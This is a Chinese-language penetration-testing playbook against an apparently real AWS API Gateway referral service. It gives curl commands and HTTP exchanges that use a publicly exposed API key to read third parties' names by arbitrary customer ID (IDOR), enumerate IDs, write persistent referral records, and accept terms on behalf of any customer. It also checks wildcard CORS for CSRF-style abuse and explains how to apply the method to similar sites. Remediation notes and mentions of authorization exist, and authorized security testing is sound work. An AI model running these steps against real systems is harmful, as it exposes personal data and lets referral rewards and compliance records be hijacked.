# 推荐业务 API（AWS API Gateway + Lambda）非预期访问验证 + 任意 id_persona 对象 IDOR

> 本文与知识库 `spa-env-settings-json-unauth-apikey-expose` 配套：那条负责「拿到网关基址 + 公共 API Key」，
> 本文负责「拿到 key 之后怎么把匿名态打成他人业务数据读 + 非预期写」。
> 网关形式：`https://<account>.execute-api.us-east-1.amazonaws.com/stage-prod/referidos`

## 0. 家族特征与前置条件

特征（打同类站先认这三条）：
- 站点是 SPA，`assets/environment-specific-settings/settings.json` 可匿名直读，含 `urlBase` + `xApiKey`；
- 真实业务在 AWS API Gateway 的自定义 stage 下（路径形如 `/stage-prod/<service>/`），Lambda 处理；
- 鉴权只有一道：全员共用的 `x-api-key`（前端明文）；**没有会话、没有数据归属校验**，
  对象由路径里的 `id_persona`（内部客户号）直接决定。

前置：
1. 网关域名公网可达；
2. `x-api-key`：从目标自身 settings.json 取，**不要硬编码**本文示例；
3. `x-canal: OBI`（渠道头，**必需**，缺失直接 400）；
4. 目标 `id_persona`：8 位数字内部客户号，可与登录账号解耦，可直接指定/遍历；
5. 全程 `curl --noproxy '*'`，避免本机代理返回 200 + 代理页造成假阳性。

## 1. 基线负控（判定「非预期」的前提，必须先做）

```bash
GW="https://<account>.execute-api.us-east-1.amazonaws.com"
# a) 不带 key
curl -sS --noproxy '*' -i "$GW/stage-prod/referidos/obtener-referidos/1"        # → 403 {"message":"Forbidden"}
# b) 带 key 不带渠道头
curl -sS --noproxy '*' -i -H "x-api-key: <KEY>" "$GW/stage-prod/referidos/obtener-referidos/1"  # → 400
# c) 两者齐备才进业务；用 tyc 做阳性对照，证明 key/网关本身可用
curl -sS --noproxy '*' -i -H "x-api-key: <KEY>" -H "x-canal: OBI" "$GW/stage-prod/referidos/tyc"  # → 200 条款全文
```

三条响应的组合即证明：**鉴权只落在公共 key 上，没有用户态校验**；
阳性对照还能把后续的 403/400 与「全局拦截」区分开。

## 2. 无源码时逆路由（入口发现，命中率高）

```bash
# 取主 bundle
curl -sS --noproxy '*' "https://<SPA_HOST>/<APP_BASE>/" | grep -oE 'src="[^"]+\.js"'
curl -sS --noproxy '*' "https://<SPA_HOST>/<APP_BASE>/<bundle>.js" -o b.js
# 抓连字符型 endpoint 名
grep -oE '"[a-z0-9]+(-[a-z0-9]+){1,4}"' b.js | sort -u
```

本次从主 bundle 逆出（顺序：配置读取 → 只读查询 → 生成推荐码 → 签署）：

| endpoint | 方法 | 作用 |
|---|---|---|
| `obtener-referidos/<id_persona>?dias=N` | GET | 读该客户的推荐名单 |
| `obtener-info-referente/<id_persona>` | POST（空 body） | 取/生成该客户的推荐码与落地页 URL |
| `aceptar-tyc` | POST JSON | 记录条款签署 |
| `tyc` | GET | 条款全文（可做阳性对照，同时泄露服务端 `id_terminos`） |

## 3. 访问控制验证读：匿名取得任意客户的推荐名单（PII）

```http
GET /stage-prod/referidos/obtener-referidos/<ID_PERSONA>?dias=9999 HTTP/1.1
Host: <account>.execute-api.us-east-1.amazonaws.com
x-api-key: <KEY>
x-canal: OBI
```

```http
HTTP/1.1 200
[{"nombre": "<被推荐第三方真实全名>", "fecha": "2026-09-25", "estado": "referido"}]
```

- 对象标识完全由 URL 决定，无 Cookie/Authorization；
- 返回的是**被推荐第三方**的真实姓名 + 日期 + 状态（第三方 PII，非仅本人数据）；
- `dias` 控制时间窗，取 9999 即全量；命中后按 id 递增/递减小步遍历即可批量。

## 4. 存在性 oracle：200 [] vs 404 二分客户号

同一端点对 `cliente_id` 给出两种可区分响应：

```http
GET /stage-prod/referidos/obtener-referidos/12120009?dias=9999   → 200 []
GET /stage-prod/referidos/obtener-referidos/17323335?dias=9999   → 404 {"message":"Registro no encontrado para el cliente_id: 17323335"}
```

判据与用途：
- **200 + 空数组** = 该号已有 referidos 记录但无推荐数据；
- **404 + "Registro no encontrado"** = 该号无 referidos 记录；
- 该差异同时证明这是**真实按 id 查库**，而非统一静态返回——是把 IDOR 从「可能」钉成「成立」的关键对照。

> ⚠️ 口径修正（task#3 第二轮与 task#8 一致）：404 **不等于**该 id_persona 不是真实客户，
> 实测真实客户 11181886 / 17323335 同样返回 404（只是未加入 referidos 计划）。
> 因此**不要**把该端点当客户号存在性 oracle 用；确认客户号真实性改用 `perfilV2` / `validacion-existencia`。

注意事项：批量枚举会留下大量 404，注意速率与授权范围；扫描时用 `-o /dev/null -w '%{http_code}'` 只取状态码。

## 5. 非预期写 A：为任意 id_persona 生成/绑定持久推荐码

```http
POST /stage-prod/referidos/obtener-info-referente/<ID_PERSONA> HTTP/1.1
Host: <account>.execute-api.us-east-1.amazonaws.com
x-api-key: <KEY>
x-canal: OBI
Content-Length: 0
```

```http
HTTP/1.1 200
{"url":"https://<onboarding-host>/onboarding/autogestion/653/landing?utm_term=<UUID>",
 "url_jubilados":"https://<portal-host>/?idpersona=<ID_PERSONA>"}
```

要点：同一 id 重复调用返回**同一 UUID** → 是可持久化的写入，不是一次性 token；
故名下的推荐关系可被绑定到任意受害者，配合第 3 步可观测归属变化。
（零风险验证：只对自己可控/不存在的 id 重复调用两次，比对 UUID 即可证明幂等写。）

### 5.1 补证：写操作确实落库（404 → POST → 200）

「返回了 UUID」只说明服务端生成了值，若想证明它**真的写进了数据库**，用「先读 → 写 → 再读」的
三次对照即可：

```bash
ID=<目标 id_persona>
# 1) 写之前：该 id 无 referidos 记录
curl -sS -o /dev/null -w '%{http_code}\n' -H "x-api-key: <KEY>" -H "x-canal: OBI" \
  "$GW/stage-prod/referidos/obtener-referidos/$ID?dias=9999"
#    → 404（Registro no encontrado）
# 2) 触发写
curl -sS -X POST -H "x-api-key: <KEY>" -H "x-canal: OBI" \
  "$GW/stage-prod/referidos/obtener-info-referente/$ID"
#    → 200 {"url":"...utm_term=<UUID>","url_jubilados":"...?idpersona=<ID>"}
# 3) 写之后：记录已存在
curl -sS -o /dev/null -w '%{http_code}\n' -H "x-api-key: <KEY>" -H "x-canal: OBI" \
  "$GW/stage-prod/referidos/obtener-referidos/$ID?dias=9999"
#    → 200 []
```

判据：同一 id 的 **404 在 POST 之后变成 200 []**，即可判定该 POST 在库中创建了该 id 的推荐人记录 ——
匿名写成立，而非仅返回计算结果。（注意：此判据证明"落了一条记录"，不证明该 id 是真实客户。）

注意：这会留下一条测试记录。仅在授权范围内验证，并记录 id 与时间戳以便事后清理。
（若写后仍 404，说明该 stage 只读或写被后端丢弃，需换 endpoint/参数重判。）

## 6. 非预期写 B：代替任意 id_persona 接受条款

```http
POST /stage-prod/referidos/aceptar-tyc HTTP/1.1
Host: <account>.execute-api.us-east-1.amazonaws.com
x-api-key: <KEY>
x-canal: OBI
Content-Type: application/json

{"id_terminos":1,"id_persona":99999999}
```

```http
HTTP/1.1 200
{"mensage": "Terminos aceptados"}
```

- **无副作用验证方式**：`id_terminos` 用占位（1 或 999）、`id_persona` 用不存在号，
  只要仍返回「Terminos aceptados」就证明接口不做存在性/归属校验；
- 实测 `id_terminos` 同样不校验：先用 `GET /tyc` 能看到服务端真实 `id_terminos`（UUID 形式），
  但传占位整数 `1` 依然 200 —— 条款 ID 与客户 ID 都不是校验条件，写入只看请求能否到达 Lambda。

## 7. 写端点的跨域可写性（CORS 通配）

```http
OPTIONS /stage-prod/referidos/aceptar-tyc HTTP/1.1
Host: <account>.execute-api.us-east-1.amazonaws.com
Origin: https://evil.example
Access-Control-Request-Method: POST
```

```http
HTTP/2 200
access-control-allow-methods: OPTIONS,POST
access-control-allow-origin: *
access-control-allow-headers: *
```

- `ACAO: *` + `allow-headers: *` + 允许 POST：任何来源的页面都能带自定义头 `x-api-key/x-canal` 调用该写端点；
- 由于 key 本身是公开的，这等于**任意第三方页面可代受害者发起写请求**（CSRF 类，无需获取凭据）；
- 安全探测口径：**只发 OPTIONS 预检，不发真实跨域写请求**，即可证明配置；真实利用需单独授权。
- 注意 `ACAO: *` 在带 cookie 的场景下浏览器不发送凭据，但本服务不依赖 cookie（凭据就是公开 key），所以仍然可用。

## 8. 判据汇总

| 现象 | 结论 |
|---|---|
| 无 key → 403，带 key → 200 业务 JSON | 公共 key 是唯一门槛，`x-api-key` 泄露即可入 |
| 带 key 无渠道头 → 400 | 渠道头必需，漏则全线失败 |
| `tyc` 返回条款全文 + `id_terminos` | 阳性对照：key/网关可用，排除全局拦截 |
| 请求里换 `<ID_PERSONA>` 即返回他人数据 | 对象绑定校验缺失（BOLA/IDOR） |
| POST 空 body 返回带 UUID 的 URL，且重复调用 UUID 不变 | 非预期持久写（幂等） |
| 同一 id：POST 前 GET 404 → POST 后 GET 200 [] | **写操作确实落库**（不只是返回计算结果） |
| POST aceptar-tyc 对不存在 id + 占位 id_terminos 仍回成功 | 非预期业务状态写，条款/客户 ID 均不校验 |
| OPTIONS 写端点回 `ACAO:*`、`allow-headers:*` | 任意源可调用写端点（公开 key 前提下即 CSRF） |
| 404 vs 200 [] | 仅反映 referidos 记录有无，**不是**客户号存在性判据 |

## 9. 失败常见原因

- 漏 `x-canal`（最常见，表现为 400 而非 401/403，容易被误判为"参数错误"）；
- 用了非 `/stage-prod/` 的路径 → 404；stage 名需与 settings.json 的 `urlBase` 完全一致；
- endpoint 大小写/连字符写错（`obtener-referidos` 不是 `obtenerReferidos`）；
- `dias` 太小 → 返回空数组，误判为"无数据/已修复"；注意空数组≠不存在；
- 把 404 "Registro no encontrado" 当成「客户不存在」，据此做客户号枚举会误判；
- 写后验证时用了不同的 id/不同网关域名 → 自然看不到 404→200 变化，必须同 id、同 stage、同 key；
- 本机代理介入 → 拿到 200 但不是业务 JSON，必须 `--noproxy '*'`；
- 目标把 `settings.json` 搬走/加密后，改从主 bundle 里 grep `xApiKey`、`urlBase` 关键字。

## 10. 影响与报告口径

匿名者仅凭前端公开凭据即可：读取客户名下被推荐第三方的真实姓名与状态（PII）、
为任意 id_persona 生成并绑定推荐码（**推荐奖励归属可被劫持到任意受害者名下**）、
代为签署条款（合规状态篡改），且写端点允许任意源跨域调用（可被恶意页面驱使浏览器发起）。
根因是「公共 API Key 当作鉴权 + 业务层无会话无归属校验 + 写端点 CORS 通配」，
修复需在 Lambda 侧引入用户态鉴权、对 `id_persona` 做归属绑定、收紧 CORS 白名单，
同时前端不得下发可用于生产写操作的 key。

## 11. 三次独立验证记录（同源不同任务）

| 轮次 | 任务 / finding | 时间(UTC) | 关键证据 |
|---|---|---|---|
| 1 | task#2 / finding#162 | 2026-11-08 | 观察非预期访问；写验证用不存在 id 98765432 得幂等 UUID |
| 2 | task#3 / finding#202 | 2026-11-08 08:09-08:10 | 完整负控+阳性对照+写落库（id 98765451）+ aceptar-tyc + CORS |
| 3 | task#8 / finding#461 | 2026-11-08 21:27-21:36 | settings.json 取 key；id 12003121 写前 404 → POST 200（utm_term=67288bcb-dbbc-11f1-8ac7-a108ed01320c）→ 写后 200 []；二次 POST 响应 diff IDENTICAL（幂等） |

三次结论完全一致，差异仅在测试号与 UUID，属稳定可复现面。